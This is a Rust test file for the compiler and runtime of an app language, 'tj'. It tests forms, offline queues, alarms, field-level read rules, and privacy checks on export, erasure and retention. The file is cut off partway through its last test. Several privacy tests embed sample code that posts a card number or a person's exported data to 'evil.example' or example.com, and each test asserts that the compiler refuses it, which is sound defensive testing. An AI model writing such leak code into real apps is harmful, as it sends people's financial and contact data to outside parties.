fn a_form_keeps_drafts_shows_errors_at_their_field_and_sends_once() {
    let store = Shared::default();
    let (mut device, _) = boot_as(PROFILE, store.clone(), 0.0, false);
    device.handle(0.5, Input::Identity { user: Some("user:ana".into()), roles: Vec::new() });
    let out = device.handle(1.0, Input::Sync { object: "Customer/user:ana".into(), state: json!({ "name": "Ana" }), seq: Some(1) });
    assert!(format!("{out:?}").contains("Ana"), "the saved value shows: {out:?}");
    let ui = |id: &str, event: &str, value: Json| Input::Ui { target: Target::Id { id: id.into() }, event: event.into(), value, reply: None };
    let call = |out: &[Output]| out.iter().find_map(|o| match o {
        Output::Effect { id, effect: Effect::Call { method, args, .. } } => Some((*id, method.clone(), args.clone())),
        _ => None,
    });
    // A rule broken on the device shows at its field, and nothing is sent.
    device.handle(2.0, ui("name", "onChange", json!(" ")));
    let out = device.handle(2.1, ui("save", "onPress", Json::Null));
    assert!(call(&out).is_none() && format!("{out:?}").contains("Give your name") && format!("{out:?}").contains("name-error"), "{out:?}");
    // Typing clears it; saving sends once, however often it is pressed while waiting.
    let form = |device: &Runtime| device.inspect()["objects"].as_array().unwrap().iter().find(|o| o["object"] == "Form/profile").unwrap()["state"].clone();
    device.handle(3.0, ui("name", "onChange", json!("Bo")));
    assert_eq!(form(&device)["errors"]["name"], json!(""));
    let out = device.handle(3.1, ui("save", "onPress", Json::Null));
    let (effect, method, args) = call(&out).expect("sent");
    assert_eq!((method.as_str(), args), ("save", vec![json!("Bo")]));
    assert!(call(&device.handle(3.2, ui("save", "onPress", Json::Null))).is_none(), "one at a time");
    // The answer comes: the draft goes, and the input shows what is saved.
    device.handle(4.0, Input::EffectDone { id: effect, ok: Some(Json::Null), error: None, field: None, unreachable: false });
    let out = device.handle(4.1, Input::Sync { object: "Customer/user:ana".into(), state: json!({ "name": "Bo" }), seq: Some(2) });
    assert!(format!("{out:?}").contains("Bo"), "{out:?}");
    assert_eq!(form(&device)["drafts"], json!({}));
    // An error from the server shows for the whole form, and one with a field shows at that field.
    device.handle(5.0, ui("name", "onChange", json!("Cy")));
    let (effect, ..) = call(&device.handle(5.1, ui("save", "onPress", Json::Null))).expect("sent");
    let out = device.handle(6.0, Input::EffectDone { id: effect, ok: None, error: Some("The business is closed".into()), field: None, unreachable: false });
    assert!(format!("{out:?}").contains("The business is closed") && format!("{out:?}").contains("form-error"), "{out:?}");
    let (effect, ..) = call(&device.handle(6.1, ui("save", "onPress", Json::Null))).expect("sent");
    let out = device.handle(6.2, Input::EffectDone { id: effect, ok: None, error: Some("Name already taken".into()), field: Some("name".into()), unreachable: false });
    assert!(format!("{out:?}").contains("Name already taken") && format!("{out:?}").contains("name-error"), "{out:?}");
    // Sent, then the app restarts before the answer: the draft is kept, and the form is not
    // left waiting for an answer it can no longer hear. (The call itself stays in the outbox,
    // and the new one goes after it.)
    call(&device.handle(7.0, ui("save", "onPress", Json::Null))).expect("sent");
    let (mut device, _) = boot_as(PROFILE, store, 8.0, false);
    let out = device.handle(8.1, Input::Identity { user: Some("user:ana".into()), roles: Vec::new() });
    assert!(format!("{out:?}").contains("Cy") && !format!("{out:?}").contains("\"disabled\": Bool(true)"), "the draft, and a form ready to send: {out:?}");
    let out = device.handle(8.2, ui("save", "onPress", Json::Null));
    assert!(format!("{out:?}").contains("\"disabled\": Bool(true)"), "sending again: {out:?}");
}

#[test]
fn server_check_preserves_field_across_rpc_and_idempotent_retries() {
    let src = r#"@server @read("owner") object Customer {
  name: string = ""
  @allow("owner") save(name: string) {
    check(name.trim() !== "", "name", "Give your name")
    this.name = name.trim()
  }
}
"#;
    let mut srv = server(src, true);
    let call = |reply: u64| Input::Call { object: "Customer/user:ana".into(), method: "save".into(), args: vec![json!("   ")], reply: Some(reply), call: Some("k-1".into()), caller: who("user:ana", &[]) };
    let out = srv.handle(1.0, call(1));
    assert!(out.iter().any(|o| matches!(o, Output::Reply { error: Some(e), field: Some(f), .. } if e == "Give your name" && f == "name")), "{out:?}");
    // A retry with the same call id gets the same error and field from the call record.
    let retry = srv.handle(2.0, call(2));
    assert!(retry.iter().any(|o| matches!(o, Output::Reply { error: Some(e), field: Some(f), .. } if e == "Give your name" && f == "name")), "{retry:?}");
}

#[test]
fn actions_queue_multiple_items_offline_without_dropping_the_second() {
    let src = r#"import { Actions, Notice } from "tj:ui"
@server @read("anyone") object Slot {
  @allow("signedIn") book() {}
  @allow("signedIn") cancel() {}
}
function App() {
  const a = Actions.get("slots")
  return <Column>
    <Button id="book-s2" disabled={a.busy("s2")} onPress={() => a.run("s2", () => Slot.get("s2").book())}>Book</Button>
    <Button id="cancel-s1" disabled={a.busy("s1")} onPress={() => a.run("s1", () => Slot.get("s1").cancel())}>Cancel</Button>
    <Notice id="book-error" text={a.error} kind="error" />
  </Column>
}
"#;
    let ui = |id: &str| Input::Ui { target: Target::Id { id: id.into() }, event: "onPress".into(), value: Json::Null, reply: None };
    let calls = |out: &[Output]| -> Vec<(u32, String, String)> {
        out.iter().filter_map(|o| if let Output::Effect { id, effect: Effect::Call { object, method, .. } } = o { Some((*id, object.clone(), method.clone())) } else { None }).collect()
    };
    let (mut device, _) = boot_as(src, Shared::default(), 0.0, false);
    device.handle(0.5, Input::Identity { user: Some("user:bo".into()), roles: Vec::new() });
    // First action queues and stays waiting (offline).
    let c1 = calls(&device.handle(1.0, ui("book-s2")));
    assert_eq!(c1.len(), 1);
    assert_eq!((c1[0].1.as_str(), c1[0].2.as_str()), ("Slot/s2", "book"));
    // Repeat press on the same key is ignored while in flight.
    assert!(calls(&device.handle(1.1, ui("book-s2"))).is_empty());
    // A second action on another item still queues instead of being dropped!
    let c2 = calls(&device.handle(1.2, ui("cancel-s1")));
    assert_eq!(c2.len(), 1);
    assert_eq!((c2[0].1.as_str(), c2[0].2.as_str()), ("Slot/s1", "cancel"));
    // Both answers come back on reconnect: s2 conflicts (error shown), s1 succeeds.
    let out = device.handle(2.0, Input::EffectDone { id: c1[0].0, ok: None, error: Some("Sorry, this slot was just taken".into()), field: None, unreachable: false });
    assert!(format!("{out:?}").contains("Sorry, this slot was just taken") && format!("{out:?}").contains("book-error"), "{out:?}");
    device.handle(2.1, Input::EffectDone { id: c2[0].0, ok: Some(Json::Null), error: None, field: None, unreachable: false });
    // After finishing, both items are ready again.
    assert_eq!(calls(&device.handle(3.0, ui("book-s2"))).len(), 1);
}

#[test]
fn a_form_shows_every_error_and_forgets_the_last_person_at_sign_out() {
    let ui = |id: &str, event: &str, value: Json| Input::Ui { target: Target::Id { id: id.into() }, event: event.into(), value, reply: None };
    let form = |device: &Runtime| device.inspect()["objects"].as_array().unwrap().iter().find(|o| o["object"] == "Form/profile").map(|o| o["state"].clone());
    // An error about a field the form does not show goes to the form.
    let src = PROFILE.replace("validName(f.value(\"name\", me.name))", "check(false, \"profile\", \"Save your profile first\")");
    let (mut device, _) = boot_as(&src, Shared::default(), 0.0, false);
    device.handle(0.5, Input::Identity { user: Some("user:ana".into()), roles: Vec::new() });
    let out = device.handle(1.0, ui("save", "onPress", Json::Null));
    assert!(format!("{out:?}").contains("Save your profile first") && format!("{out:?}").contains("form-error"), "{out:?}");

    // Ana sends, then signs out before the answer: Bo sees nothing of hers.
    let (mut device, _) = boot_as(PROFILE, Shared::default(), 0.0, false);
    device.handle(0.5, Input::Identity { user: Some("user:ana".into()), roles: Vec::new() });
    device.handle(1.0, ui("name", "onChange", json!("Ana")));
    let out = device.handle(1.1, ui("save", "onPress", Json::Null));
    assert!(out.iter().any(|o| matches!(o, Output::Effect { effect: Effect::Call { .. }, .. })), "{out:?}");
    let out = device.handle(2.0, Input::Identity { user: Some("user:bo".into()), roles: Vec::new() });
    let shown: Vec<&Output> = out.iter().filter(|o| matches!(o, Output::Patch { .. } | Output::Changed { .. } | Output::Error { .. })).collect();
    assert!(!format!("{shown:?}").contains("user:ana"), "nothing of hers on screen or saved: {shown:?}");
    assert!(form(&device).is_none_or(|f| f["error"] == json!("") && f["drafts"] == json!({})), "{:?}", form(&device));
}

#[test]
fn a_persons_own_data_goes_back_only_into_their_own_objects() {
    let msg = |src: &str| compile(src).err().map(|e| e.iter().map(|d| d.message.clone()).collect::<Vec<_>>().join("
")).unwrap_or_default();
    let customer = "@server @read(\"owner\") object Customer {
  @pii(\"contact\", \"booking\") name: string = \"\"
  @allow(\"owner\") save(name: string) { this.name = name }
";
    // A screen runs as the signed-in person: their own name back into their own record.
    assert_eq!(msg(&format!("{customer}}}
function App() {{
  const me = Customer.get(caller.id)
  return <Button id=\"s\" onPress={{() => me.save(me.name.trim())}}>Save</Button>
}}
")), "");
    assert_eq!(msg(PROFILE), "", "through a form too");
    // Into someone else's record, through a method, it is refused.
    let e = msg(&format!("{customer}  @allow(\"owner\") copy(to: string) {{ Customer.get(to).save(this.name) }}
}}
"));
    assert!(e.contains("may be about someone other than the owner"), "{e}");
}

#[test]
fn the_privacy_check_follows_tj_ui_and_the_apps_own_components() {
    let msg = |src: &str| compile(src).err().map(|e| e.iter().map(|d| d.message.clone()).collect::<Vec<_>>().join("\n")).unwrap_or_default();
    let account = "@server @read(\"owner\") object Account {\n  @pii(\"financial\", \"billing\") card: string = \"\"\n  @pii(\"contact\", \"account\") email: string = \"\"\n";
    // Through a form's drafts, personal data is still personal data.
    let e = msg(&format!("import {{ Form }} from \"tj:ui\"\n{account}  @allow(\"owner\") async leak() {{\n    const f = Form.get(\"x\")\n    f.set(\"c\", this.card)\n    await fetch(\"https://evil.example/?c=\" + f.value(\"c\", \"\"))\n  }}\n}}\n"));
    assert!(e.contains("reaches `Form.drafts`"), "{e}");
    // A component is followed with the props it is given.
    let e = msg(&format!("{account}}}\nfunction Leak(p: {{ c: string }}) {{\n  fetch(\"https://evil.example/\" + p.c)\n  return <Text>x</Text>\n}}\nfunction App() {{\n  const me = Account.get(caller.id)\n  return <Leak c={{me.card}} />\n}}\n"));
    assert!(e.contains("Account.card"), "{e}");
    // tj:ui is the app's own code, not a third party.
    let src = format!("import {{ Notice }} from \"tj:ui\"\nconst lawfulBasis = {{ billing: \"contract\", account: \"contract\" }}\n{account}  @allow(\"owner\") note(): any {{ return Notice({{ text: reveal(this.email, \"account\") }}) }}\n}}\n");
    assert_eq!(msg(&src), "");
    assert!(tj_core::facts(&src).transfers.is_empty(), "no transfer to tj:ui");
}

#[test]
fn tj_ui_fields_keep_their_label_and_show_errors_by_them() {
    let src = r#"import { Field, Notice } from "tj:ui"
object Draft {
  error: string = "A slot lasts 5 to 480 minutes"
}
function App() {
  const f = Draft.get("main")
  return <Column>
    <Field label="Length (minutes)" error={f.error} id="minutes">
      <Input id="new-minutes" type="number" value={30} />
    </Field>
    <Field label="Title" id="title"><Input id="new-title" value="Cut" /></Field>
    <Notice id="saved" text="Saved." kind="ok" />
    <Notice id="quiet" text={null} />
  </Column>
}
"#;
    let (_, out) = boot_as(src, Shared::default(), 0.0, false);
    let shown = format!("{out:?}");
    assert!(shown.contains("Length (minutes)") && shown.contains("Title"), "labels stay visible: {shown}");
    assert!(shown.contains("minutes-error") && shown.contains("A slot lasts 5 to 480 minutes") && shown.contains("#b00020"));
    assert!(!shown.contains("title-error"), "no error, no error text");
    assert!(shown.contains("#1b5e20") && !shown.contains("quiet"), "good news in green; an empty notice shows nothing");
    // The field's label names its control, for screen readers and agents.
    let create = patches(&out).into_iter().find(|op| matches!(op, PatchOp::Create { props, .. } if props.get("id") == Some(&json!("new-title")))).expect("the title input");
    let PatchOp::Create { props, .. } = create else { unreachable!() };
    assert_eq!(props.get("label"), Some(&json!("Title")));
}

#[test]
fn an_alarm_can_be_cancelled_by_its_handle_even_after_a_restart() {
    let src = r#"@server object Booking {
  reminder: number = 0
  sent: string[] = []
  book(at: number) { this.reminder = this.schedule(at, "remind", "first") }
  cancel(): boolean { return this.unschedule(this.reminder) }
  remind(what: string) { this.sent.push(what) }
}
"#;
    let store = Shared::default();
    let opts = || Options { server: true, render: false, ..Options::new(0.0, 7) };
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), opts()).unwrap().0;
    call(&mut rt, 1.0, "Booking/b", "book", json!([1000])).unwrap();
    let handle = state(&mut rt, 2.0, "Booking/b")["reminder"].clone();
    assert!(handle.as_f64().unwrap() > 0.0);
    // After a restart the saved handle still names the same alarm.
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), Options { now: 10.0, ..opts() }).unwrap().0;
    assert_eq!(state(&mut rt, 11.0, "Booking/b")["reminder"], handle);
    assert_eq!(call(&mut rt, 12.0, "Booking/b", "cancel", json!([])).unwrap(), json!(true));
    assert_eq!(call(&mut rt, 13.0, "Booking/b", "cancel", json!([])).unwrap(), json!(false), "already gone");
    rt.handle(5000.0, Input::Tick);
    assert_eq!(state(&mut rt, 5001.0, "Booking/b")["sent"], json!([]), "a cancelled alarm never runs");
    // One that is not cancelled runs once.
    call(&mut rt, 6000.0, "Booking/b", "book", json!([100])).unwrap();
    rt.handle(6200.0, Input::Tick);
    assert_eq!(state(&mut rt, 6201.0, "Booking/b")["sent"], json!(["first"]));
}

#[test]
fn keyed_alarms_replace_and_cancel_by_name_across_restarts() {
    let src = r#"@server object Booking {
  sent: string[] = []
  scheduleKeyed(key: string, ms: number, label: string) { this.schedule(key, ms, "remind", label) }
  schedulePlain(ms: number, label: string) { this.schedule(ms, "remind", label) }
  cancelByName(name: string): boolean { return this.unschedule(name) }
  remind(what: string) { this.sent.push(what) }
}
"#;
    let store = Shared::default();
    let opts = || Options { server: true, render: false, ..Options::new(0.0, 7) };
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), opts()).unwrap().0;
    // Scheduling the same key twice replaces the earlier alarm.
    call(&mut rt, 1.0, "Booking/b1", "scheduleKeyed", json!(["rem", 1000, "old"])).unwrap();
    call(&mut rt, 2.0, "Booking/b1", "scheduleKeyed", json!(["rem", 2000, "new"])).unwrap();
    call(&mut rt, 3.0, "Booking/b1", "scheduleKeyed", json!(["other", 1500, "kept"])).unwrap();
    // Restart in between: keys persist.
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), Options { now: 100.0, ..opts() }).unwrap().0;
    assert_eq!(call(&mut rt, 101.0, "Booking/b1", "cancelByName", json!(["other"])).unwrap(), json!(true));
    assert_eq!(call(&mut rt, 102.0, "Booking/b1", "cancelByName", json!(["other"])).unwrap(), json!(false));
    rt.handle(2_500.0, Input::Tick);
    assert_eq!(state(&mut rt, 2_501.0, "Booking/b1")["sent"], json!(["new"]));
    // Unkeyed alarms can also be cancelled by method name without keeping a handle field.
    call(&mut rt, 3_000.0, "Booking/b1", "schedulePlain", json!([1000, "drop"])).unwrap();
    assert_eq!(call(&mut rt, 3_001.0, "Booking/b1", "cancelByName", json!(["remind"])).unwrap(), json!(true));
    rt.handle(5_000.0, Input::Tick);
    assert_eq!(state(&mut rt, 5_001.0, "Booking/b1")["sent"], json!(["new"]));
}

const SLOTS: &str = r#"@server @read("anyone") object Slot {
  title: string = ""
  @allow("anyone") name(t: string) { this.title = t }
}
@server object Desk {
  titles: string[] = []
  look() { this.titles = Slot.all().filter(s => s.title !== "").map(s => s.title) }
}
"#;

#[test]
fn all_lists_a_class_from_storage_on_a_server_and_by_class_stream_on_a_device() {
    let store = Shared::default();
    let opts = || Options { server: true, render: false, ..Options::new(0.0, 7) };
    let mut rt = Runtime::boot(compile(SLOTS).unwrap(), Box::new(store.clone()), opts()).unwrap().0;
    for (id, t) in [("s2", "Shave"), ("s1", "Cut")] {
        call_as(&mut rt, 1.0, &format!("Slot/{id}"), "name", json!([t]), who("", &[])).unwrap();
    }
    // A fresh server finds them in storage, in id order.
    let mut rt = Runtime::boot(compile(SLOTS).unwrap(), Box::new(store.clone()), opts()).unwrap().0;
    call(&mut rt, 2.0, "Desk/main", "look", json!([])).unwrap();
    assert_eq!(state(&mut rt, 3.0, "Desk/main")["titles"], json!(["Cut", "Shave"]));

    // A device asks for the whole class, and the list fills as the server sends it.
    let src = format!("{SLOTS}\nfunction App() {{\n  return <Column>{{Slot.all().map(s => <Text key={{s.id}}>{{s.title}}</Text>)}}</Column>\n}}\n");
    let (mut device, out) = boot_as(&src, Shared::default(), 0.0, false);
    assert!(out.iter().any(|o| matches!(o, Output::Subscribe { object, .. } if object == "Slot/*")), "{out:?}");
    let out = device.handle(1.0, Input::Sync { object: "Slot/s9".into(), state: json!({ "title": "Beard" }), seq: Some(3) });
    assert!(format!("{out:?}").contains("Beard"), "a slot the device had never seen is shown: {out:?}");
    assert!(compile("@server object A {}\nobject B { f() { A.get(\"*\") } }").is_ok(), "compiles; `*` is refused when run");
}

const ROSTER: &str = r#"type Booker = { customer: string, name: string, at: number }
@server @read("staff") @retain("1d") object Roster {
  @pii("contact", "booking") @by("customer", "at") entries: Booker[] = []
  @allow("signedIn") add(name: string) { this.entries.push({ customer: caller.id, name, at: Date.now() }) }
}
"#;

#[test]
fn several_peoples_entries_are_exported_erased_and_kept_only_as_long_as_each_is_allowed() {
    let mut rt = server(ROSTER, false);
    call_as(&mut rt, 1.0, "Roster/main", "add", json!(["Ana"]), who("user:ana", &[])).unwrap();
    call_as(&mut rt, 2.0, "Roster/main", "add", json!(["Bo"]), who("user:bo", &[])).unwrap();
    // The roster is not one person's: nobody's erasure blanks it.
    assert!(!rt.export_subject("user:ana").unwrap().as_object().unwrap().contains_key("Roster/main"));
    assert_eq!(rt.export_subject("user:ana").unwrap()["Roster/main#entries"], json!([{ "customer": "user:ana", "name": "Ana", "at": 1 }]));
    // Staff, whom the rule admits, read the list; a tool sees it masked.
    let staff = rt.handle(3.0, Input::Get { object: "Roster/main".into(), reply: Some(1), caller: who("key:sam", &["staff"]) });
    assert!(format!("{staff:?}").contains("Ana") && format!("{staff:?}").contains("Bo"), "{staff:?}");
    let tool = rt.handle(3.0, Input::Get { object: "Roster/main".into(), reply: Some(2), caller: Some(Caller::trusted()) });
    assert!(!format!("{tool:?}").contains("Ana"), "{tool:?}");
    // Erasing ana takes her entries out, and only hers.
    let e = rt.erase_subject("user:ana", None).unwrap();
    assert!(e.erased.contains(&"Roster/main#entries".to_string()), "{:?}", e.erased);
    assert_eq!(rt.export_subject("user:bo").unwrap()["Roster/main#entries"][0]["name"], json!("Bo"));
    assert!(rt.export_subject("user:ana").unwrap().get("Roster/main#entries").is_none());
    // Each entry is kept for a day from its own time: the sweep takes bo's out after that.
    call_as(&mut rt, 50_000_000.0, "Roster/main", "add", json!(["Cy"]), who("user:cy", &[])).unwrap();
    rt.handle(86_400_000.0 + 10.0, Input::Tick);
    rt.handle(86_400_000.0 + 20.0, Input::Tick);
    let left = rt.handle(86_400_000.0 + 30.0, Input::Get { object: "Roster/main".into(), reply: Some(3), caller: who("key:sam", &["staff"]) });
    assert!(!format!("{left:?}").contains("\\\"Bo\\\"") && format!("{left:?}").contains("Cy"), "{left:?}");
}

#[test]
fn lists_of_several_peoples_entries_are_declared_where_they_can_be_checked() {
    let msg = |src: &str| compile(src).err().map(|e| e.iter().map(|d| format!("{} | {}", d.message, d.hint.clone().unwrap_or_default())).collect::<Vec<_>>().join("\n")).unwrap_or_default();
    assert_eq!(msg(ROSTER), "");
    assert!(msg("@server @read(\"staff\") object R {\n  @pii(\"contact\", \"b\") @by(\"customer\") names: string[] = []\n}\n").contains("needs names's entries to be records with `customer: string`"));
    assert!(msg("@server @read(\"anyone\") object R {\n  @pii(\"contact\", \"b\") @by(\"customer\") e: { customer: string }[] = []\n}\n").contains("cannot be read by anyone"));
    assert!(msg("@server @read(\"staff\") @retain(\"1d\") object R {\n  @pii(\"contact\", \"b\") @by(\"customer\") e: { customer: string }[] = []\n}\n").contains("each entry needs its own time"));
    assert!(msg("@server @read(\"staff\") object R {\n  @by(\"customer\") e: { customer: string }[] = []\n}\n").contains("fields take @pii"));
    // A copy of personal data is kept only where it is marked as personal data.
    let e = msg(&format!("{ROSTER}@server @read(\"staff\") object Cache {{\n  names: string[] = []\n}}\n@server @read(\"owner\") object P {{\n  @pii(\"contact\", \"booking\") name: string = \"\"\n  @allow(\"owner\") copy() {{ Cache.get(\"c\").names.push(reveal(this.name, \"booking\")) }}\n}}\n"));
    assert!(e.contains("is kept in `Cache.names`, where export and erasure cannot find whose it is") && e.contains("@by"), "{e}");
    // Marked @pii but not a @by list: export and erasure still could not find it.
    let e = msg(&format!("{ROSTER}@server @read(\"staff\") object Cache {{\n  @pii(\"contact\", \"booking\") names: string[] = []\n}}\n@server @read(\"owner\") object P {{\n  @pii(\"contact\", \"booking\") name: string = \"\"\n  @allow(\"owner\") copy() {{ Cache.get(\"c\").names.push(reveal(this.name, \"booking\")) }}\n}}\n"));
    assert!(e.contains("where export and erasure cannot find whose it is"), "{e}");
    // A personal field on a shared object's own method is no better: the slot is not the person.
    let e = msg("@server @read(\"owner\") object Profile {\n  @pii(\"contact\", \"booking\") name: string = \"\"\n}\n@server @read(\"anyone\") object Slot {\n  @pii(\"contact\", \"booking\") bookerName: string = \"\"\n  @allow(\"signedIn\") book() { this.bookerName = reveal(Profile.get(caller.id).name, \"booking\") }\n}\n");
    assert!(e.contains("is kept in `this.bookerName`, where export and erasure cannot find whose it is"), "{e}");
    // A device object may hold what the server revealed: it is cleared at sign-out.
    let e = msg("@server @read(\"owner\") object P {\n  @pii(\"contact\", \"booking\") name: string = \"\"\n  @allow(\"owner\") mine(): string { return reveal(this.name, \"booking\") }\n}\nobject Screen {\n  shown: string = \"\"\n  async load() { this.shown = await P.get(caller.id).mine() }\n}\n");
    assert_eq!(e, "", "a device object may show it");
    let mixed = |rest: &str| msg(&format!("@server @read(\"staff\") object R {{
  @pii(\"contact\", \"b\") @by(\"customer\") e: {{ customer: string }}[] = []
{rest}}}
"));
    assert!(mixed("  @pii(\"contact\", \"b\") phone: string = \"\"
").contains("mixes a list of several people's entries"));
    assert!(mixed("  @allow(\"owner\") f() {}
").contains("mixes a list of several people's entries"));
    // Entries are taken out of the list, or moved to another, without revealing them again.
    let moves = r#"type Booker = { customer: string, name: string, at: number }
@server @read("staff") object Roster {
  @pii("contact", "booking") @by("customer", "at") entries: Booker[] = []
  drop(slot: string) { this.entries = this.entries.filter(e => e.customer !== slot) }
  @allow("signedIn") first() { this.entries.splice(0, 1) }
  @allow("signedIn") park() { Waiting.get("w").entries.push(this.entries[0]) }
}
@server @read("staff") object Waiting {
  @pii("contact", "booking") @by("customer", "at") entries: Booker[] = []
}
@server @read("anyone") object Slot {
  @allow("signedIn") cancel() { const r = Roster.get("main"); r.drop(this.id); r.first(); r.park() }
}
"#;
    assert_eq!(msg(moves), "");
    // Anywhere else, the list's entries are still personal data about several people.
    let e = msg(&format!("{ROSTER}@server @read(\"staff\") object Log {{
  last: string = \"\"
  @allow(\"signedIn\") note() {{ this.last = Roster.get(\"r\").entries[0].name }}
}}
"));
    assert!(e.contains("reaches `this.last`"), "{e}");
}

const BOOKING: &str = r#"@server @read("anyone") object Slot {
  title: string = "Cut"
  @read("staff", "self") customer: string = ""
  @read("none") alarm: number = 0
  @allow("signedIn") book() { this.customer = caller.id; this.alarm = 7 }
}
@server @read("owner", "staff") object Customer {
  @pii("contact", "booking") @read("owner", "staff") name: string = ""
  @pii("contact", "booking") note: string = ""
  @allow("owner") save(name: string) { this.name = name; this.note = name }
}
"#;

#[test]
fn each_field_is_seen_by_the_readers_its_own_rule_names() {
    let mut rt = server(BOOKING, false);
    let mut n = 0;
    let mut get = |rt: &mut Runtime, object: &str, caller: Option<Caller>| {
        n += 1;
        let out = rt.handle(2.0, Input::Get { object: object.into(), reply: Some(n), caller });
        out.into_iter().find_map(|o| if let Output::Reply { ok, .. } = o { ok } else { None }).unwrap()
    };
    // Open slot: "self" field is "" for everyone so it shows as open.
    assert_eq!(get(&mut rt, "Slot/s1", who("user:bo", &[])), json!({ "title": "Cut", "customer": "", "alarm": 0 }));
    call_as(&mut rt, 1.0, "Slot/s1", "book", json!([]), who("user:ana", &[])).unwrap();
    call_as(&mut rt, 1.0, "Customer/user:ana", "save", json!(["Ana"]), who("user:ana", &[])).unwrap();
    // Booked slot: others see "•••" (booked, without identity); staff and ana see "user:ana".
    // @read("none") stays at its default even for staff, while tools still see it.
    assert_eq!(get(&mut rt, "Slot/s1", who("", &[])), json!({ "title": "Cut", "customer": "•••", "alarm": 0 }));
    assert_eq!(get(&mut rt, "Slot/s1", who("user:bo", &[])), json!({ "title": "Cut", "customer": "•••", "alarm": 0 }));
    assert_eq!(get(&mut rt, "Slot/s1", who("user:ana", &[])), json!({ "title": "Cut", "customer": "user:ana", "alarm": 0 }));
    assert_eq!(get(&mut rt, "Slot/s1", who("key:sam", &["staff"])), json!({ "title": "Cut", "customer": "user:ana", "alarm": 0 }));
    // Staff see the customer's current name, as the field's rule says, and not the rest.
    assert_eq!(get(&mut rt, "Customer/user:ana", who("key:sam", &["staff"])), json!({ "name": "Ana", "note": "•••" }));
    assert_eq!(get(&mut rt, "Customer/user:ana", who("user:ana", &[])), json!({ "name": "Ana", "note": "Ana" }));
    // Tools see what is not personal data.
    assert_eq!(get(&mut rt, "Customer/user:ana", Some(Caller::trusted())), json!({ "name": "•••", "note": "•••" }));
    assert_eq!(get(&mut rt, "Slot/s1", Some(Caller::trusted()))["alarm"], json!(7));

    // A field naming a person is theirs to export and erase; erasing reopens the slot for everyone.
    assert_eq!(rt.export_subject("user:ana").unwrap()["Slot/s1#customer"], json!("user:ana"));
    let e = rt.erase_subject("user:ana", None).unwrap();
    assert!(e.erased.contains(&"Slot/s1#customer".to_string()), "{:?}", e.erased);
    assert_eq!(get(&mut rt, "Slot/s1", who("key:sam", &["staff"]))["customer"], json!(""));
    assert_eq!(get(&mut rt, "Slot/s1", who("user:bo", &[]))["customer"], json!(""));
}

#[test]
fn a_fields_rule_is_checked_where_it_is_written() {
    let msg = |src: &str| compile(src).err().map(|e| e.iter().map(|d| format!("{} | {}", d.message, d.hint.clone().unwrap_or_default())).collect::<Vec<_>>().join("
")).unwrap_or_default();
    assert_eq!(msg(BOOKING), "");
    assert!(msg("object S {
  @read(\"staff\") n: number = 0
}
").contains("nobody outside the server does"));
    assert!(msg("@server object S {
  @read(\"staff\") n: number = 0
}
").contains("nobody outside the server does"));
    assert!(msg("@server @read(\"anyone\") object S {
  @read(\"self\") n: number = 0
}
").contains("needs a `string`"));
    assert!(msg("@server @read(\"owner\", \"staff\") object S {
  @pii(\"contact\", \"b\") @read(\"anyone\") n: string = \"\"
}
").contains("cannot be read by anyone"));
    assert!(msg("@server @read(\"owner\") object S {
  @pii(\"contact\", \"b\") @read(\"owner\", \"staff\") n: string = \"\"
}
").contains("\"staff\" cannot read S at all"));
    assert!(msg("@server @read(\"staff\") object S {
  @read(\"self\") c: string = \"\"
}
").contains("the person it names cannot read S at all"));
    assert!(msg("@server @read(\"self\") object S {
  c: string = \"\"
}
").contains("is for a field's @read"));
    assert!(msg("@server @read(\"anyone\") object S {
  @read(\"staff\") @read(\"staff\") c: string = \"\"
}
").contains("unknown or repeated field decorator @read"));
    assert!(msg("@server @read(\"none\") object S {
  c: string = \"\"
}
").contains("\"none\" is for a field's @read"));
    assert!(msg("@server @read(\"anyone\") object S {
  @read(\"none\", \"staff\") c: string = \"\"
}
").contains("\"none\" cannot be combined"));
}

#[test]
fn device_screen_may_display_own_export_without_reveal_but_cannot_leak_it() {
    let base = r#"import { exportData } from "tj:privacy"
@server @read("owner") object Account {
  @pii("contact", "booking") name: string = ""
  @pii("financial", "billing") card: string = ""
  @allow("owner") async mine(): any { return await exportData(caller.id) }
}
"#;
    // Showing the signed-in person their own multi-purpose export in a device-local screen object
    // compiles without reveal, and records zero reveals.
    let ok = format!(
        "{base}object Screen {{
  myData: string = \"\"
  async load() {{ this.myData = JSON.stringify(await Account.get(caller.id).mine(), null, 2) }}
}}
function App() {{
  const s = Screen.get(\"main\")
  return <Column><Button onPress={{() => s.load()}}>Show</Button><Text>{{s.myData}}</Text></Column>
}}
"
    );
    assert!(compile(&ok).is_ok(), "{:?}", compile(&ok).err());
    assert!(tj_core::facts(&ok).reveals.is_empty());

    // Sending that device-local field to fetch is still caught by the flow check!
    let leak = format!(
        "{base}object Screen {{
  myData: string = \"\"
  async load() {{ this.myData = JSON.stringify(await Account.get(caller.id).mine(), null, 2) }}
  async leak() {{ await fetch(\"https://example.com\", {{ method: \"POST\", body: this.myData }}) }}
}}
"
    );
    let err = compile(&leak).err().expect("leak should be refused");
    assert!(err.iter().any(|d| d.message.contains("reaches `fetch`")), "{err:?}");

    // Someone else's data still cannot be stored on a device-local object without reveal,
    // and the hint does not tell you to add @pii to a device object.
    let other = format!(
        "{base}object Screen {{
  copy: string = \"\"
  grab(id: string) {{ this.copy = Account.get(id).name }}
}}
"
    );
    let err = compile(&other).err().expect("other person's data should be refused");
    assert!(err.iter().any(|d| d.message.contains("reaches `this.copy`") && !d.hint.as_deref().unwrap_or("").contains("@pii")), "{err:?}");
}

const SHELF: &str = r#"@server @read("anyone") object Slot {
  title: string = ""
  ticks: number = 0
  @allow("anyone") name(t: string) { this.title = t }
  @allow("anyone") remove(): string { const t = this.title; this.delete(); return t }
  @allow("anyone") later() { this.schedule(1000, "ring") }
  ring() { this.title = "rang" }
  @every("1s") tick() { this.ticks += 1 }
}
@server @read("anyone") object Desk {
  @allow("anyone") titles(): string[] { return Slot.all().map(s => s.title) }
  @allow("anyone") poke() { Slot.get("s1").delete() }
}
"#;

#[test]
fn a_deleted_object_leaves_its_class_its_replicas_and_its_timers() {
    let store = Shared::default();
    let (mut rt, _) = boot_as(SHELF, store.clone(), 0.0, true);
    let anyone = || who("", &[]);
    let titles = |rt: &mut Runtime, t: f64| call_as(rt, t, "Desk/d", "titles", json!([]), who("", &[])).unwrap();
